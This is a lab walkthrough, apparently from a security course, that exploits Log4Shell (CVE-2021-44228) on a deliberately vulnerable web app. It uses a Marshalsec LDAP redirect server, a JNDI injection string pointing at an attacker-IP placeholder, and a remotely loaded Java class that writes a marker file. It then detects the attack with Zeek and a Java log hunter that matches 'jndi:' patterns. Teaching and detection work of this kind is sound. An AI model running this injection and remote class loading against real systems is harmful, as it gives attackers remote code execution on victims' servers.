
---

# Prerequisites

1. **Victim Linux Machine** (Ubuntu)
   - Web application vulnerable to Log4Shell (CVE-2021-44228). This will be provided.
   - Java 8 or higher.
   - Zeek fully installed and set up.

2. **Kali Attacker Machine**
   - Marshalsec for hosting a malicious LDAP server.
   - Java 8 or higher.
   - Python for hosting payloads.

3. **Network Setup**
   - Both machines should be on the same network or able to communicate with each other.

4. **Tools and Resources**
   - Java Development Kit (JDK) installed on both machines.
   - Access to the vulnerable `vulnerable-webapp` Java application.
   - A basic understanding of how to read and analyze logs (optional).

---

# Setup

## Victim Machine: Deploy Vulnerable Web Application

1. **Install Java**:
   On the victim machine, install Java 8 or higher:
```bash
sudo apt update
sudo apt install openjdk-17-jdk -y
java -version
sudo reboot now
```

Just in case, we will set the following:

```bash
echo "export JAVA_HOME=/usr/lib/jvm/java-17-openjdk-amd64" >> ~/.bashrc
source ~/.bashrc
```

2. **Download Vulnerable WebApp**:
   Obtain the vulnerable web application. We will be using this one from philsmart:
```bash
wget https://github.com/philsmart/vulnerable-webapp/releases/download/v1.5.1/vulnerable-webapp-1.5.1.jar
```

3. **Run the Web Application**:
   Start the application with LDAP support enabled:
```bash
java -Dspring.profiles.active=ldap -jar <APP>.jar
```
   The application will run on port `8080` by default.

4. **Verify the WebApp**:
   Access the web application in a browser:
```
http://<victim_machine_ip>:8080/
```
   Use the default credentials: `jblogs` / `pa55word`.

---

## Attacker Machine: Set Up Exploitation Environment

1. **Install Java and Maven**:
   Ensure Java and Maven are installed:
```bash
sudo apt update
sudo apt install openjdk-17-jdk maven -y
java -version
mvn -version
```

2. **Clone Marshalsec**:
   Clone the repository and build the malicious LDAP server:
```bash
git clone https://github.com/mbechler/marshalsec.git
cd marshalsec
mvn clean package -DskipTests
```

   If it errors, make sure the -DskipTests flag is recognized properly, it is case sensitive.

3. **Open Malicious LDAP Server**:

   The following command will open up the LDAP server. A classpath is set where Java can find all the compiled classes/dependencies needed, the compiled jar file is run, and a console will be opened in the terminal. The URL specified will be used later, as it is the LDAP server which will be providing the malicious response to the victim. The victims webapp will interpret this URL as an instruction to fetch and load a remote class (the payload). This payload can be a shell, instructions to exfiltrate data, or anything else. We will be creating a file for this demonstration.

```bash
java -cp target/marshalsec-0.0.3-SNAPSHOT.all.jar marshalsec.jndi.LDAPRefServer "http:<ATTACKER_IP>:8080/#Exploit"
```

4. **Host a Payload**:
   In a new terminal and directory we will create a malicious Java class file to run on the victim host from the attacker machine.

```bash
nano Exploit.java
```
   
   We will be using the following code for this test, adjust as needed to your environment, or experiment with reverse shells if you wish:

```java
import java.io.File;
import java.io.IOException;

public class Exploit {
    static {
      try {
        File file = new File("/tmp/rce_success");
        if (file.createNewFile()) {
            System.out.println("File Created.");
        } else {
            System.out.println("File Already Exists or cannot be made.");
}
} catch (IOException e) {e.printStackTrace();}}}
```

   We will then open an http server to this directory so our LDAP redirection can download the classfile and run it.

```bash
python3 -m http.server 8080
```

---

# Exploitation

1. **Trigger the Vulnerability**:
   On the vulnerable web app, inject the JNDI payload into a loggable field. For this webapp it is in the /user-admin page:

![](https://files.catbox.moe/gmyaj8.png)

   The input we will put in the text field is the following:
```
${jndi:ldap://<attacker_ip>:1389/Exploit}
```

2. **Monitor the Attack**:
   - Verify the LDAP server receives the request.
   - Confirm the payload is fetched in the http server terminal.

3. **Post-Exploitation**:
   Once the class is fetched, we will check if our payload deployed on the victims machine. In this case it is just creating a file.

```bash
ls /tmp/ | grep rce_success
```

If successful, we should see a result of this file existing.

---

# Detection and Hunting

Let's detect this with Zeek. Remove the rce_success file from before.

1. **Zeek**:
   - Make a new directory for the zeek files.
   - Open the zeek listener:
```bash
sudo /opt/zeek/bin/zeek -i ens160
```
   - Repeat the earlier exploitation steps.
   - Stop the Zeek listener.
   - Verify that exploitation was successful by running `ls /tmp/ | grep rce_success` again.

2. **Hunting using Zeek + Java**:
   In the theme of Java, we will also be creating a .java file to hunt this exploitation. We will be using the http.log file created by Zeek to find all of the suspicious connections. The following java file will be made:

```java
import java.io.*;                                                                                                                                                                                                                           
import java.net.URLDecoder;                                                                                                                                                                                                                 
import java.nio.charset.StandardCharsets;                                                                                                                                                                                                   
import java.util.*;                                                                                                                                                                                                                         
                                                                                                                                                                                                                                            
public class Log4ShellHunter {                                                                                                                                                                                                              
    public static void main(String[] args) {                                                                                                                                                                                                
        String logFile = "/home/user1/log4jhunt/http.log";  //ADJUST TO YOUR DIRECTORY!                                                                                                                                                                                
                                                                                                                                                                                                                                            
        // exploitable patterns of interest                                                                                                                                                                                                 
        List<String> patterns = Arrays.asList("jndi:", "ldap:");                                                                                                                                                                            
                                                                                                                                                                                                                                            
        try (BufferedReader br = new BufferedReader(new FileReader(logFile))) {                                                                                                                                                             
            String line;                                                                                                                                                                                                                    
            List<String> headers = null;                                                                                                                                                                                                    
            int lineNumber = 0;                                                                                                                                                                                                             
                                                                                                                                                                                                                                            
            while ((line = br.readLine()) != null) {                                                                                                                                                                                        
                lineNumber++;                                                                                                                                                                                                               
                                                                                                                                                                                                                                            
                // skip metadata                                                                                                                                                                                                            
                if (line.startsWith("#")) {                                                                                                                                                                                                 
                    if (line.startsWith("#fields")) {                                                                                                                                                                                       
                        headers = Arrays.asList(line.substring(8).split("\t"));                                                                                                                                  
                    }                                                                                                                                                                                                                       
                    continue;
                }

                if (headers != null) {
                    String[] fields = line.split("\t");
                    Map<String, String> row = new HashMap<>();
                    for (int i = 0; i < headers.size() && i < fields.length; i++) {
                        row.put(headers.get(i), fields[i]);
                    }

                    String uri = decodeField(row.getOrDefault("uri", ""));
                    String host = decodeField(row.getOrDefault("host", ""));
                    String originIP = row.getOrDefault("id.orig_h"," Unknown");

                    if (containsPattern(uri, patterns) || containsPattern(host, patterns)) {
                        System.out.println("Suspicious Request Detected:");
                        System.out.println(" Line Number: " + lineNumber);
                        System.out.println(" Origin IP: " + originIP);
                        System.out.println(" URI: " + uri);
                        System.out.println(" Host: " + host);
                        System.out.println("-----------------------------");
                    }
                }
            }
        } catch (IOException e) {
            e.printStackTrace();
        }
    }

    private static String decodeField(String field) {
        try {
            return URLDecoder.decode(field, StandardCharsets.UTF_8.name());
        } catch (UnsupportedEncodingException e) {
            return field;
        }
    }

    private static boolean containsPattern(String field, List<String> patterns) {
        for (String pattern : patterns) {
            if (field.contains(pattern)) {
                return true;
            }
        }
        return false;
    }
}
```

   The source code can also be found [here](https://github.com/nxriv/FOR440-final/blob/main/Log4ShellHunter.java).

   We'll now compile and run this .java file:
```bash
javac Log4ShellHunter.java
java Log4ShellHunter
```

   If successful our output should look like this.

![](https://files.catbox.moe/oq4ex2.png)

---

# Notes and Considerations

1. **Java Version Compatibility**:
   Ensure that the vulnerable web app and payload are compatible with the Java version used.

2. **Network Configuration**:
   Verify connectivity between the victim and attacker machines.

3. **Safe Environment**:
   Perform this in a controlled and authorized lab setup.

4. **Credits**:
   Credit to https://github.com/philsmart for the vulnerable web application used in this demonstration.

---